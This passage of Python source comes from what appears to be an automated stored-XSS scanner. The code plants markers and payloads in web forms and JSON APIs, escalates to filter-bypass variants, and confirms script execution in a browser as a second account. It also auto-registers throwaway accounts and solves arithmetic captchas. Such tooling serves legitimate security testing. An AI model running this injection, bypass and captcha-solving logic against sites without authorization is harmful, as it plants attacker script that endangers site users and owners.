            "kind": kind, "token": token, "endpoint": form.action,
            "page_url": form.page_url, "field": field,
            "status_code": status_code,
            "planter_identity": self._identity_label(self.planter),
            "render_url": form.page_url, "cleanup_status": "pending",
            "timestamp": datetime.now(timezone.utc).isoformat(),
        })

    def _plant(self, form: PostForm, field: str, value: str,
               kind: str) -> FetchResult | None:
        """One stored plant, capped and recorded for cleanup reporting."""
        if self._stored_plant_count() >= self.config.max_stored_plants:
            return None
        try:
            result = self.fetcher.post(
                form.action, form.build_fields(field, value),
                identity=self.planter)
        except BudgetExhausted:
            self.stats["budget_exhausted"] = True
            return None
        except FetchError:
            self.stats["fetch_errors"] += 1
            return None
        self.plants.append({
            "kind": kind, "token": value if kind != "payload"
                     else value,
            "endpoint": form.action, "page_url": form.page_url,
            "field": field, "status_code": result.status,
            "planter_identity": self._identity_label(self.planter),
            "render_url": None, "cleanup_status": "pending",
            "timestamp": datetime.now(timezone.utc).isoformat(),
        })
        self._bump("stored_plants")
        return result

    def _render_candidates(self, form: PostForm) -> list[str]:
        candidates: list[str] = []
        for url in [form.page_url, form.action, *self.config.seeds,
                    *self._crawled_urls]:
            normalized = normalize_url(url) or url
            host = urlsplit(normalized).hostname
            if host and self.scope.allows(host) \
                    and normalized not in candidates:
                candidates.append(normalized)
            if len(candidates) >= 12:
                break
        return candidates

    def _find_render(self, form: PostForm,
                     marker: str) -> tuple[str, str] | None:
        """Find where a planted marker renders, as the viewer identity."""
        for url in self._render_candidates(form):
            try:
                result = self.fetcher.fetch(url, identity=self.viewer)
            except BudgetExhausted:
                self.stats["budget_exhausted"] = True
                return None
            except FetchError:
                continue
            if marker in result.body:
                return result.final_url, result.body
        # SPA stored surfaces render client-side; marker may only exist
        # in the DOM. Check form page and seed in the browser as viewer.
        browser = self._dom_browser_or_none()
        marker_fn = getattr(browser, "marker", None) if browser else None
        if marker_fn is not None:
            self._browser_set_identity(self.viewer, form.page_url)
            for url in [form.page_url, *self.config.seeds[:1]]:
                self._bump("browser_navigations")
                try:
                    probe = marker_fn(url, marker, reset_url=url,
                                      wait_ms=self.config.dom_wait_ms)
                except Exception:
                    continue
                if probe.get("landed"):
                    return url, ""
        return None

    def _confirm_render(self, render_url: str,
                        nonce: str,
                        advance_clicks: int = 0) -> dict[str, Any]:
        """xss_probe a render URL as the viewer identity."""
        self._browser_set_identity(self.viewer, render_url)
        confirmer = self._confirmer_or_none()
        if advance_clicks and isinstance(confirmer, BrowserConfirmer):
            self._bump("browser_confirms")
            self._bump("browser_navigations")
            return confirmer(render_url, nonce, render_url,
                             wait_ms=self.config.dom_wait_ms,
                             advance_clicks=advance_clicks)
        return self._confirm(render_url, nonce, reset_url=render_url)

    def test_stored_point(self, form: PostForm,
                          field: str) -> dict[str, Any] | None:
        """Plant marker, find render, plant payload, confirm as viewer."""
        marker = "lasrstored" + secrets.token_hex(4)
        if self._plant(form, field,
                       marker + PROBE_CHARS + marker, "marker") is None:
            return None
        found = self._find_render(form, marker)
        if found is None:
            self._cleanup_plants(form, field, None)
            return None
        render_url, body = found
        self._bump("stored_rendered")
        for plant in self.plants:
            if plant["endpoint"] == form.action \
                    and plant["field"] == field:
                plant["render_url"] = render_url
        context = "html"
        chars: dict[str, str] = {}
        if body and marker in body:
            context = classify_context(body, body.index(marker))
            chars = analyze_reflection(body, marker)["chars"]
        finding: dict[str, Any] = {
            "type": "stored", "url": form.action,
            "page_url": form.page_url, "render_url": render_url,
            "parameter": field, "location": "stored",
            "contexts": [context], "chars": chars, "occurrences": 1,
            "status": "reflected", "payload": None, "payload_name": None,
            "nonce": None, "signals": None, "screenshot": None,
            "negative_control": None,
            "planter_identity": self._identity_label(self.planter),
            "viewer_identity": self._identity_label(self.viewer),
            "marker": marker,
            "timestamp": datetime.now(timezone.utc).isoformat(),
        }
        # Marker probe chars came back encoded in HTML context: the
        # sink escapes. Tier-1 would only plant noise, but tier-2
        # entity/srcdoc variants still get their capped chance.
        escaped_sink = bool(body) and context == "html" \
            and chars.get("<") == "encoded"
        finding["tier1_attempts"] = 0
        finding["bypass_attempts"] = 0
        if self.config.browser and (not escaped_sink
                                    or self.config.bypass):
            nonce = "lasr" + secrets.token_hex(6)
            ladder = payloads_for_context(context, nonce) \
                if body else dom_payloads(nonce)
            entries = [{"name": e["name"], "payload": e["payload"],
                        "nonce": nonce, "tier": 1, "technique": None}
                       for e in ladder[:self.config
                                       .max_payloads_per_point]]
            observations = [{
                "payload": marker + PROBE_CHARS + marker,
                "status": 200, "body": body, "nonce": marker}]
            executed_entry = None
            index = 0
            while index < len(entries):
                entry = entries[index]
                index += 1
                if entry["tier"] == 1:
                    finding["tier1_attempts"] += 1
                else:
                    finding["bypass_attempts"] += 1
                    self._bump("bypass_attempts")
                if self._plant(form, field, str(entry["payload"] or ""),
                               "payload") is None:
                    break
                self.plants[-1]["token"] = entry["nonce"]
                self.plants[-1]["nonce"] = entry["nonce"]
                self.plants[-1]["render_url"] = render_url
                if entry["tier"] == 2:
                    self.plants[-1]["bypass_technique"] = \
                        entry["technique"]
                verdict = self._confirm_render(render_url,
                                               str(entry["nonce"] or ""))
                if verdict.get("executed"):
                    executed_entry = (entry, verdict)
                    break
                if index == len(entries) and entry["tier"] == 1:
                    # Tier-1 exhausted: profile from the render
                    # body as viewer, then queue tier-2 variants.
                    try:
                        rendered = self.fetcher.fetch(
                            render_url, identity=self.viewer)
                        observations.append({
                            "payload": " ".join(
                                str(e["payload"] or "") for e in entries),
                            "status": rendered.status,
                            "body": rendered.body, "nonce": nonce})
                    except (BudgetExhausted, FetchError):
                        pass
                    for variant in self._bypass_variants(
                            finding, context if body else "dom",
                            observations, 200):
                        entries.append({**variant, "tier": 2})
            if executed_entry is not None:
                entry, verdict = executed_entry
                benign = "lasrbenign" + secrets.token_hex(4)
                self._plant(form, field, benign, "negative-control")
                if self.plants and \
                        self.plants[-1]["kind"] == "negative-control":
                    self.plants[-1]["render_url"] = render_url
                control_nonce = "lasr" + secrets.token_hex(6)
                control = self._confirm_render(render_url, control_nonce)
                finding.update({
                    "payload": entry["payload"],
                    "payload_name": entry["name"], "context": context,
                    "probe_url": render_url, "nonce": entry["nonce"],
                    "signals": verdict.get("signals"),
                    "screenshot": verdict.get("screenshot"),
                    "evidence_sha256": verdict.get("evidence_sha256"),
                    "negative_control": {
                        "executed": bool(control.get("executed")),
                        "nonce": control_nonce},
                    "status": "suspect" if control.get("executed")
                              else "confirmed",
                    "payload_tier": entry["tier"],
                    "bypass_technique": entry.get("technique"),
                })
                if entry["tier"] == 2 and \
                        finding["status"] == "confirmed":
                    self._bump("bypass_confirmed")
            elif "filter_profile" not in finding:
                self._bypass_variants(
                    finding, context if body else "dom",
                    observations, 200)
        finding["cleanup_status"] = self._cleanup_plants(
            form, field, render_url)
        if finding["status"] == "confirmed":
            self._bump("stored_confirmed")
        return finding

    def _cleanup_plants(self, form: PostForm, field: str,
                        render_url: str | None) -> str:
        """Try discoverable delete paths; always report the outcome.

        A delete link/form counts only when its surrounding HTML
        contains one of our plant tokens, so unrelated delete actions
        are never triggered blindly.
        """
        mine = [p for p in self.plants
                if p["endpoint"] == form.action and p["field"] == field
                and p["cleanup_status"] == "pending"]
        if not mine:
            return "cleaned"
        tokens = [str(p["token"]) for p in mine if p.get("token")]
        pages = [url for url in [render_url, form.page_url, form.action]
                 if url]
        attempted = False
        for _round in range(len(mine) + 2):
            acted = False
            for page_url in pages:
                try:
                    result = self.fetcher.fetch(page_url,
                                                identity=self.planter)
                except (BudgetExhausted, FetchError):
                    continue
                body = result.body
                for match in re.finditer(
                        r'href=["\']([^"\']*(?:delete|remove)[^"\']*)["\']',
                        body, re.IGNORECASE):
                    window = body[max(0, match.start() - 600):
                                  match.end() + 200]
                    if not any(token in window for token in tokens):
                        continue
                    target = _safe_urljoin(result.final_url, match.group(1))
                    host = urlsplit(target).hostname
                    if not host or not self.scope.allows(host):
                        continue
                    try:
                        self.fetcher.fetch(target, identity=self.planter)
                        attempted = acted = True
                    except (BudgetExhausted, FetchError):
                        pass
                    break
                if acted:
                    break
                parser = _PageParser()
                try:
                    parser.feed(body)
                except Exception:
                    continue
                for delete_form in parser.forms:
                    action = delete_form.get("action") or ""
                    if not re.search(r"delete|remove", action,
                                     re.IGNORECASE):
                        continue
                    at = body.lower().find(action.lower())
                    window = body[max(0, at - 600):at + 600] \
                        if at >= 0 else ""
                    if not any(token in window for token in tokens):
                        continue
                    target = _safe_urljoin(result.final_url, action)
                    host = urlsplit(target).hostname
                    if not host or not self.scope.allows(host):
                        continue
                    try:
                        if delete_form.get("method") == "post":
                            self.fetcher.post(
                                target, list(delete_form["fields"]),
                                identity=self.planter)
                        else:
                            self.fetcher.fetch(target,
                                               identity=self.planter)
                        attempted = acted = True
                    except (BudgetExhausted, FetchError):
                        pass
                    break
                if acted:
                    break
            if not acted:
                break
        # Verify tokens are gone from the render page as viewer.
        status = "no_delete_path" if not attempted else "not_cleaned"
        verify_url = render_url or form.page_url
        if verify_url:
            try:
                check = self.fetcher.fetch(verify_url,
                                           identity=self.viewer)
                if not any(token in check.body for token in tokens):
                    status = "cleaned" if attempted else "not_present"
            except (BudgetExhausted, FetchError):
                pass
        for plant in mine:
            plant["cleanup_status"] = status
        return status

    # -- Phase 4: API/JSON stored lane ----------------------------------
    def _api_base(self) -> str:
        parts = urlsplit(self.config.seeds[0])
        return urlunsplit((parts.scheme, parts.netloc, "/", "", ""))

    def _discover_api_endpoints(self) -> list[ApiEndpoint]:
        """Endpoints from config, OpenAPI, bundle/network paths.

        Every endpoint records its discovery source. Config-supplied
        endpoints are assisted mode and labelled as such.
        """
        found: dict[tuple[str, str], ApiEndpoint] = {}

        def add(endpoint: ApiEndpoint) -> None:
            existing = found.get(endpoint.key)
            if existing is None:
                found[endpoint.key] = endpoint
                return
            # Prefer richer schema/config data over bare path guesses.
            if endpoint.fields and not existing.fields:
                existing.fields = endpoint.fields
                existing.schema_fields = endpoint.schema_fields
                existing.required = endpoint.required
                existing.source = endpoint.source
            if endpoint.render_routes and not existing.render_routes:
                existing.render_routes = endpoint.render_routes

        config = self._api_config_data
        for raw in config.get("endpoints") or []:
            if not isinstance(raw, dict) or not raw.get("path"):
                continue
            method = str(raw.get("method") or "POST").upper()
            path = str(raw["path"])
            fields = [str(f) for f in raw.get("fields") or []]
            kind = classify_api_endpoint(method, path) or "content"
            add(ApiEndpoint(
                method=method, path=path, source="config",
                fields=fields, kind=kind,
                render_routes=[str(r) for r in
                               raw.get("render_routes") or []]))
        for name in ("register", "login"):
            raw = config.get(name)
            if isinstance(raw, dict) and raw.get("path"):
                add(ApiEndpoint(
                    method=str(raw.get("method") or "POST").upper(),
                    path=str(raw["path"]), source="config", kind=name,
                    fields=[str(f) for f in raw.get("fields") or []]))

        # OpenAPI/Swagger probe at common same-scope paths.
        base = self._api_base()
        for probe_path in _OPENAPI_PATHS:
            if self.stats["budget_exhausted"]:
                break
            try:
                result = self.fetcher.request_json(
                    "GET", urljoin(base, probe_path))
            except BudgetExhausted:
                self.stats["budget_exhausted"] = True
                break
            except FetchError:
                continue
            if result.status != 200 or "{" not in result.body[:200]:
                continue
            try:
                doc = json.loads(result.body)
            except ValueError:
                continue
            endpoints = parse_openapi(doc)
            if endpoints:
                for endpoint in endpoints:
                    if endpoint.kind in ("content", "register", "login"):
                        add(endpoint)
                break

        # Bundle-mined and rendered-network API paths.
        for raw_path in sorted(self._api_paths_discovered):
            path = re.sub(r"/\d+(?=/|$)", "/{id}", raw_path.rstrip("/"))
            if not path:
                continue
            for method in ("POST", "PUT", "PATCH"):
                ep_kind = classify_api_endpoint(method, path)
                if ep_kind is None:
                    continue
                # One create method per path from bare discovery;
                # reviews-style sub-resources are commonly PUT.
                if ep_kind == "content" and "review" in path:
                    if method != "PUT":
                        continue
                elif method != "POST":
                    continue
                add(ApiEndpoint(method=method, path=path,
                                source="bundle/network", kind=ep_kind))
                break

        # Auth heuristic fallbacks, only when discovery found none.
        kinds = {e.kind for e in found.values()}
        if "register" not in kinds:
            for path in ("/api/Users", "/api/auth/register",
                         "/rest/user/register", "/api/register"):
                add(ApiEndpoint(method="POST", path=path,
                                source="heuristic", kind="register"))
                break
        if "login" not in kinds:
            for path in ("/rest/user/login", "/api/auth/login",
                         "/api/login", "/rest/login"):
                add(ApiEndpoint(method="POST", path=path,
                                source="heuristic", kind="login"))
                break
        endpoints = list(found.values())
        self._api_endpoints = endpoints
        self.stats["api_endpoints_discovered"] = len(endpoints)
        self.stats["api_content_endpoints"] = sum(
            1 for e in endpoints if e.kind == "content")
        self.discovery["api_endpoints"] = [e.public() for e in endpoints]
        return endpoints

    def _api_json(self, method: str, url: str, payload: Any = None,
                  identity: str | None = None
                  ) -> tuple[int, Any, str]:
        try:
            result = self.fetcher.request_json(
                method, url, payload, identity=identity)
        except BudgetExhausted:
            self.stats["budget_exhausted"] = True
            return 0, None, ""
        except FetchError:
            self.stats["fetch_errors"] += 1
            return 0, None, ""
        parsed: Any = None
        try:
            parsed = json.loads(result.body) if result.body else None
        except ValueError:
            parsed = None
        return result.status, parsed, result.body

    def _security_question_id(self) -> Any:
        base = self._api_base()
        candidates = [p for p in sorted(self._api_paths_discovered)
                      if "security" in p.lower()
                      and "question" in p.lower()]
        candidates += ["/api/SecurityQuestions", "/api/SecurityQuestions/"]
        for path in candidates[:3]:
            status, parsed, _body = self._api_json(
                "GET", urljoin(base, path))
            if status == 200:
                found = _find_id(parsed)
                if found is not None:
                    return found
        return 1

    def _register_accounts(self, endpoints: list[ApiEndpoint]) -> bool:
        """Create throwaway A/B accounts and log both in.

        Credentials are generated in memory only. Reports carry the
        labels A/B and mechanism names, never values.
        """
        register_eps = [e for e in endpoints if e.kind == "register"]
        login_eps = [e for e in endpoints if e.kind == "login"]
        if not register_eps or not login_eps:
            self._api_auth_note = "no register/login endpoint discovered"
            return False
        base = self._api_base()
        question_id = self._security_question_id()
        ok_labels: list[str] = []
        for label in ("A", "B"):
            suffix = secrets.token_hex(5)
            email = f"lasr-{label.lower()}-{suffix}@example.com"
            password = "Lasr!" + secrets.token_urlsafe(12)
            registered = False
            for endpoint in register_eps[:3]:
                payload: dict[str, Any] = {
                    "email": email, "password": password,
                    "passwordRepeat": password,
                    "username": f"lasr{label.lower()}{suffix}",
                    "name": f"lasr{label.lower()}{suffix}",
                    "securityQuestion": {"id": question_id},
                    "securityAnswer": "lasr-answer",
                }
                extra = self._api_config_data.get("register_extra") or {}
                if isinstance(extra, dict):
                    payload.update(extra)
                status, _parsed, _body = self._api_json(
                    endpoint.method, endpoint.url(base), payload)
                if status in (200, 201):
                    registered = True
                    break
            account: dict[str, Any] = {
                "label": label, "registered": registered,
                "logged_in": False,
                "cleanup_status": "account_not_deleted: no safe "
                                  "self-delete attempted",
            }
            self._api_accounts.append(account)
            if not registered:
                continue
            self._bump("api_accounts_created")
            for endpoint in login_eps[:3]:
                status, parsed, _body = self._api_json(
                    endpoint.method, endpoint.url(base),
                    {"email": email, "password": password},
                    identity=label)
                token = _find_token(parsed)
                if status in (200, 201) and token:
                    self._api_tokens[label] = token
                    user_id = _find_id(parsed)
                    if user_id is not None:
                        self._api_user_ids[label] = user_id
                    if self.identities is not None:
                        ident = self.identities.get(label)
                        if ident is not None:
                            ident.headers["Authorization"] = \
                                f"Bearer {token}"
                    account["logged_in"] = True
                    account["auth_mechanism"] = (
                        "bearer token header plus localStorage "
                        f"key '{self._api_config_data.get('token_storage_key') or 'token'}'")
                    ok_labels.append(label)
                    break
        if len(ok_labels) < 2:
            self._api_auth_note = (
                "registration/login incomplete for labels: "
                + ",".join(ok_labels or ["none"]))
            return bool(ok_labels)
        self.planter = "A"
        self.viewer = "B"
        return True

    def _api_payload(self, endpoint: ApiEndpoint, field: str,
                     value: str, label: str | None) -> dict[str, Any]:
        payload: dict[str, Any] = {field: value}
        known = set(endpoint.fields) | set(endpoint.required)
        fillers: dict[str, Any] = {
            "rating": 5, "stars": 5, "score": 5,
            "author": "lasr-test@example.com",
            "email": "lasr-test@example.com",
            "name": "lasrtest", "title": "lasrtest",
            "message": "lasrtest", "comment": "lasrtest",
            "description": "lasrtest", "body": "lasrtest",
            "text": "lasrtest", "content": "lasrtest",
        }
        for name in known:
            if name in payload:
                continue
            lowered = name.lower()
            if lowered in ("userid", "user_id") and \
                    self._api_user_ids.get(label or "") is not None:
                payload[name] = self._api_user_ids[label or ""]
            elif lowered in fillers:
                payload[name] = fillers[lowered]
            elif endpoint.schema_fields.get(name) == "integer":
                payload[name] = 1
            elif endpoint.schema_fields.get(name) == "boolean":
                payload[name] = True
        # Feedback-style endpoints commonly require a rating even
        # when no schema was discovered.
        if "feedback" in endpoint.path.lower() and "rating" not in payload:
            payload["rating"] = 5
        if "review" in endpoint.path.lower() and "author" not in payload:
            payload["author"] = "lasr-test@example.com"
        extra = self._api_config_data.get("extra_fields") or {}
        if isinstance(extra, dict):
            for key, val in extra.items():
                payload.setdefault(str(key), val)
        return payload

    def _captcha_fields(self) -> dict[str, Any]:
        """Solve a simple math captcha the target itself serves.

        Some content endpoints (feedback/contact) require captchaId
        plus the answer to an arithmetic question fetched from a
        captcha endpoint. Only plain arithmetic expressions are
        evaluated, via AST, never eval().
        """
        import ast
        import operator as _op

        base = self._api_base()
        candidates = [p for p in sorted(self._api_paths_discovered)
                      if "captcha" in p.lower()]
        candidates += ["/rest/captcha", "/api/captcha", "/captcha"]
        for path in candidates[:4]:
            status, parsed, _body = self._api_json(
                "GET", urljoin(base, path), identity=self.planter)
            if status != 200 or not isinstance(parsed, dict):
                continue
            captcha_id = parsed.get("captchaId") or parsed.get("id")
            question = str(parsed.get("captcha") or
                           parsed.get("question") or "")
            expr = re.sub(r"[^0-9+\-*/(). ]", "", question).strip()
            if captcha_id is None or not expr or len(expr) > 200:
                continue
            try:
                tree = ast.parse(expr, mode="eval")
                ops = {ast.Add: _op.add, ast.Sub: _op.sub,
                       ast.Mult: _op.mul, ast.Div: _op.truediv}

                def _eval(node: Any) -> float:
                    if isinstance(node, ast.Expression):
                        return _eval(node.body)
                    if isinstance(node, ast.Constant) and \
                            isinstance(node.value, (int, float)):
                        return float(node.value)
                    if isinstance(node, ast.BinOp) and \
                            type(node.op) in ops:
                        return ops[type(node.op)](
                            _eval(node.left), _eval(node.right))
                    if isinstance(node, ast.UnaryOp) and \
                            isinstance(node.op, ast.USub):
                        return -_eval(node.operand)
                    raise ValueError("unsupported captcha expression")

                answer = _eval(tree)
            except (SyntaxError, ValueError, ZeroDivisionError,
                    RecursionError):
                continue
            if answer == int(answer):
                answer = int(answer)
            return {"captchaId": captcha_id, "captcha": str(answer)}
        return {}

    def _api_plant(self, endpoint: ApiEndpoint, field: str, value: str,
                   kind: str) -> tuple[int, Any] | None:
        if self._stored_plant_count() >= self.config.max_stored_plants:
            return None
        url = endpoint.url(self._api_base())
        payload = self._api_payload(endpoint, field, value, self.planter)
        status, parsed, _body = self._api_json(
            endpoint.method, url, payload, identity=self.planter)
        if status >= 400:
            # Content endpoints often gate on a math captcha; fetch
            # and answer it once, same plant, budget still counted.
            captcha = self._captcha_fields()
            if captcha:
                retry = dict(payload)
                retry.update(captcha)
                status, parsed, _body = self._api_json(
                    endpoint.method, url, retry, identity=self.planter)
        if status == 0:
            return None
        self.plants.append({
            "kind": kind, "token": value, "endpoint": url,
            "page_url": None, "field": field,
            "status_code": status,
            "planter_identity": self._identity_label(self.planter),
            "render_url": None, "cleanup_status": "pending",
            "api": True, "method": endpoint.method,
            "plant_id": _find_id(parsed),
            "timestamp": datetime.now(timezone.utc).isoformat(),
        })
        self._bump("stored_plants")
        self._bump("api_plants")
        return status, parsed

    # -- API render discovery -------------------------------------------
    # Every discovered route is a viewer candidate: operator routes,
    # seeds, all SPA routes, and all crawled pages, ranked by content
    # keywords from the endpoint path and field, plus detail routes
    # with the plant id substituted into route templates. Checking is
    # capped (max_api_render_routes) and stops at the first DOM
    # landing; a route whose own API response carries the marker is
    # kept as a network-correlated candidate for the payload ladder
    # even when the marker never becomes visible DOM text.

    @staticmethod
    def _render_tokens(text: str) -> set[str]:
        tokens: set[str] = set()
        for token in re.split(r"[^a-z0-9]+", (text or "").lower()):
            if not token:
                continue
            tokens.add(token)
            if len(token) > 3 and token.endswith("s"):
                tokens.add(token[:-1])
            if len(token) > 4 and token.endswith("ies"):
                tokens.add(token[:-3] + "y")
        return tokens

    def _api_render_score(self, url: str, endpoint: ApiEndpoint,
                          field: str | None = None) -> int:
        parts = urlsplit(url)
        route_text = parts.path + " " + parts.fragment
        tokens = self._render_tokens(route_text)
        endpoint_tokens = self._render_tokens(endpoint.path) | \
            self._render_tokens(field or "")
        endpoint_tokens -= {"api", "rest", "v1", "v2", "v3", "id"}
        # Singular and plural forms are one keyword, not two hits.
        endpoint_tokens = {
            token for token in endpoint_tokens
            if not (len(token) > 3 and token.endswith("s")
                    and token[:-1] in endpoint_tokens)}
        score = 0
        for token in endpoint_tokens:
            if token in tokens:
                score += 30
            elif any(token in route_token or route_token in token
                     for route_token in tokens if len(route_token) > 3):
                score += 12
        content_words = {
            "comment": 14, "review": 14, "feedback": 14, "post": 12,
            "feed": 12, "home": 10, "wall": 10, "guestbook": 12,
            "forum": 10, "blog": 10, "article": 10, "message": 10,
            "chat": 10, "timeline": 10, "dashboard": 8, "profile": 8,
            "about": 8, "contact": 8, "list": 6, "detail": 6,
            "view": 5, "item": 5, "note": 8, "ticket": 8,
            "support": 6, "complaint": 10, "bio": 6,
        }
        for word, weight in content_words.items():
            if word in tokens:
                score += weight
        if parts.path in ("", "/") and not parts.fragment.strip("/"):
            score += 18  # home/feed renders stored content by default
        penalties = {"login": 30, "register": 30, "signup": 30,
                     "admin": 12, "basket": 20, "cart": 20,
                     "order": 20, "checkout": 60, "payment": 60,
                     "logout": 80, "delete": 80}
        for word, penalty in penalties.items():
            if word in tokens:
                score -= penalty
        return score

    @staticmethod
    def _substitute_plant_id(template: str,
                             plant_id: Any) -> tuple[str, str | None]:
        """Fill {id}/:id/[id] or a numeric segment with the plant id.

        Returns (url, detail_template) where detail_template keeps a
        {plant_id} placeholder so payload and control plants, which
        get their own ids, can rebuild their detail URL.
        """
        if plant_id is None:
            return template, None
        pid = quote(str(plant_id), safe="")
        patterns = (r"\{[^}]+\}", r":[A-Za-z_][A-Za-z0-9_]*",
                    r"\[[^\]]+\]")
        for pattern in patterns:
            if re.search(pattern, template):
                return (re.sub(pattern, pid, template, count=1),
                        re.sub(pattern, "{plant_id}", template,
                               count=1))
        match = re.search(r"/(\d+|[0-9a-fA-F-]{36})(?=/|$|#|\?)",
                          template)
        if match:
            start, end = match.span(1)
            return (template[:start] + pid + template[end:],
                    template[:start] + "{plant_id}" + template[end:])
        return template, None

    def _api_render_candidates(
            self, endpoint: ApiEndpoint, field: str | None = None,
            plant_id: Any = None) -> list[dict[str, Any]]:
        base = self._api_base()
        found: dict[str, dict[str, Any]] = {}

        def add(url: str, source: str, bonus: int = 0,
                detail_template: str | None = None,
                force: bool = False) -> None:
            if not url:
                return
            host = urlsplit(url).hostname
            if not host or not self.scope.allows(host):
                return
            tokens = self._render_tokens(
                urlsplit(url).path + " " + urlsplit(url).fragment)
            if not force and tokens & {"logout", "delete", "payment",
                                       "checkout"}:
                return
            score = bonus + self._api_render_score(url, endpoint, field)
            existing = found.get(url)
            if existing is None or score > existing["score"]:
                found[url] = {"url": url, "source": source,
                              "score": score,
                              "detail_template": detail_template}

        # Operator-named routes first; {id} placeholders take the
        # plant id, bare names are SPA fragment routes.
        for route in endpoint.render_routes:
            if route.startswith("http"):
                template = route
            elif route.startswith("/"):
                template = urljoin(base, route)
            else:
                template = urljoin(base, "/#/" + route.strip("/"))
            url, detail = self._substitute_plant_id(template, plant_id)
            add(url, "operator-route", bonus=100,
                detail_template=detail, force=True)
        for seed in self.config.seeds:
            add(seed, "seed", bonus=45)
        for route in self._spa_routes:
            template = urljoin(base, "/#/" + route.strip("/"))
            url, detail = self._substitute_plant_id(template, plant_id)
            add(url, "spa-route", bonus=25, detail_template=detail)
        for crawled in self._crawled_urls:
            parts = urlsplit(crawled)
            # Path only: query values from crawl are stale examples,
            # and a query reflection is not a stored render.
            template = urlunsplit((parts.scheme, parts.netloc,
                                   parts.path or "/", "", ""))
            if template.rstrip("/").endswith(
                    ("/openapi.json", "/swagger.json")):
                continue
            url, detail = self._substitute_plant_id(template, plant_id)
            add(url, "crawled-page", bonus=20, detail_template=detail)
        # Synthesized detail routes from the collection segment:
        # /comments/<id> and /#/comments/<id> shapes.
        if plant_id is not None:
            collection = re.sub(r"/\{[^}]+\}$", "", endpoint.path)
            collection = re.sub(r"/:[A-Za-z_][A-Za-z0-9_]*$", "",
                                collection)
            segment = collection.rstrip("/").rsplit("/", 1)[-1]
            if segment and segment not in ("api", "rest"):
                pid = quote(str(plant_id), safe="")
                for template in (
                        urljoin(base, f"/{segment}/{{plant_id}}"),
                        urljoin(base, f"/#/{segment}/{{plant_id}}")):
                    # Guessed shape, so it ranks below proven list
                    # routes and seeds but stays inside the cap.
                    add(template.replace("{plant_id}", pid),
                        "detail-route", bonus=15,
                        detail_template=template)
        ranked = sorted(found.values(),
                        key=lambda c: (-c["score"], c["url"]))
        return ranked[:self.config.max_api_render_routes]

    def _api_render_routes(self, endpoint: ApiEndpoint) -> list[str]:
        return [c["url"] for c in
                self._api_render_candidates(endpoint)]

    def _api_read_urls(self, endpoint: ApiEndpoint,
                       plant_id: Any = None) -> list[str]:
        base = self._api_base()
        collection = re.sub(r"/\{[^}]+\}$", "", endpoint.path)
        collection = re.sub(r"/:[A-Za-z_][A-Za-z0-9_]*$", "", collection)
        urls = [urljoin(base, collection)]
        if plant_id is not None:
            urls.append(urljoin(
                base, f"{collection}/{quote(str(plant_id), safe='')}"))
        elif collection != endpoint.path:
            urls.append(endpoint.url(base))
        return urls

    def _api_find_render(self, endpoint: ApiEndpoint, marker: str,
                         field: str | None = None,
                         plant_id: Any = None
                         ) -> dict[str, Any] | None:
        """Find where the marker renders, as viewer B.

        Returns a render dict (url, via, interaction plan, detail
        template, correlated API paths) or None when the marker is
        not even readable back through the API. An api-readback-only
        result proves storage, not a render sink, and the caller
        does not plant payloads for it.
        """
        read_urls = self._api_read_urls(endpoint, plant_id)
        api_render: str | None = None
        for url in read_urls:
            status, _parsed, body = self._api_json(
                "GET", url, identity=self.viewer)
            if status == 200 and marker in body:
                api_render = url
                break
        candidates = self._api_render_candidates(
            endpoint, field, plant_id)
        known_paths = [urlsplit(u).path for u in read_urls]
        browser = self._dom_browser_or_none()
        render_marker = getattr(browser, "render_marker", None) \
            if browser else None
        marker_fn = getattr(browser, "marker", None) if browser else None
        correlated: dict[str, Any] | None = None
        if self.config.browser and (render_marker or marker_fn):
            queue = list(candidates)
            seen: set[str] = set()
            checked = 0
            cap = self.config.max_api_render_routes
            while queue and checked < cap:
                candidate = queue.pop(0)
                url = candidate["url"]
                if url in seen:
                    continue
                seen.add(url)
                checked += 1
                self._bump("browser_navigations")
                self._bump("api_render_routes_checked")
                self._browser_set_identity(self.viewer, url)
                try:
                    if render_marker is not None:
                        probe = render_marker(
                            url, marker,
                            wait_ms=self.config.dom_wait_ms,
                            max_interactions=self.config
                            .max_api_render_interactions,
                            plant_id=plant_id,
                            known_api_paths=known_paths)
                    elif marker_fn is not None:
                        try:
                            probe = marker_fn(
                                url, marker, reset_url=url,
                                wait_ms=self.config.dom_wait_ms,
                                advance_clicks=self.config
                                .max_api_render_interactions)
                        except TypeError:
                            probe = marker_fn(
                                url, marker, reset_url=url,
                                wait_ms=self.config.dom_wait_ms)
                    else:
                        continue
                except Exception:
                    continue
                interaction = probe.get("interaction") or {
                    "search": False, "clicks": 0,
                    "network_correlated": False, "api_paths": []}
                self._bump("api_render_interactions",
                           int(interaction.get("clicks") or 0)
                           + (1 if interaction.get("search") else 0))
                if interaction.get("network_correlated"):
                    self._bump("api_render_network_correlated")
                    if correlated is None:
                        correlated = {**candidate,
                                      "interaction": interaction}
                # Detail links carrying the plant id jump the queue,
                # including a guessed candidate already ranked lower.
                for link in reversed(probe.get("detail_links") or []):
                    if link in seen:
                        continue
                    queue[:] = [c for c in queue if c["url"] != link]
                    _u, detail = self._substitute_plant_id(
                        link, plant_id)
                    queue.insert(0, {
                        "url": link, "source": "detail-route",
                        "score": candidate["score"] + 40,
                        "detail_template": detail})
                if probe.get("landed"):
                    via = candidate["source"]
                    if interaction.get("network_correlated"):
                        via = "network-correlated"
                    elif interaction.get("search"):
                        via = "search-ui"
                    elif interaction.get("clicks"):
                        via = "pagination"
                    return {"url": url, "via": via,
                            "interaction": interaction,
                            "detail_template":
                                candidate.get("detail_template"),
                            "score": candidate["score"],
                            "source": candidate["source"]}
        # Server-rendered fallback: marker in the HTML body as viewer
        # (attribute or hydration renders the DOM check can miss).
        # API JSON bodies do not count as a render.
        http_checked = 0
        for candidate in candidates:
            if http_checked >= 12 or self.stats["budget_exhausted"]:
                break
            url = candidate["url"]
            if "#" in url or urlsplit(url).path in known_paths:
                continue
            http_checked += 1
            try:
                result = self.fetcher.fetch(url, identity=self.viewer)
            except BudgetExhausted:
                self.stats["budget_exhausted"] = True
                break
            except FetchError:
                continue
            if marker in result.body and \
                    "json" not in result.content_type:
                return {"url": result.final_url, "via": "server-page",
                        "interaction": {"search": False, "clicks": 0,
                                        "network_correlated": False,
                                        "api_paths": []},
                        "detail_template":
                            candidate.get("detail_template"),
                        "score": candidate["score"],
                        "source": candidate["source"]}
        if correlated is not None:
            # The route loads an API response carrying the marker;
            # the payload ladder plus negative control decides
            # execution even though marker text stayed out of the DOM.
            return {"url": correlated["url"],
                    "via": "network-correlated",
                    "interaction": correlated["interaction"],
                    "detail_template":
                        correlated.get("detail_template"),
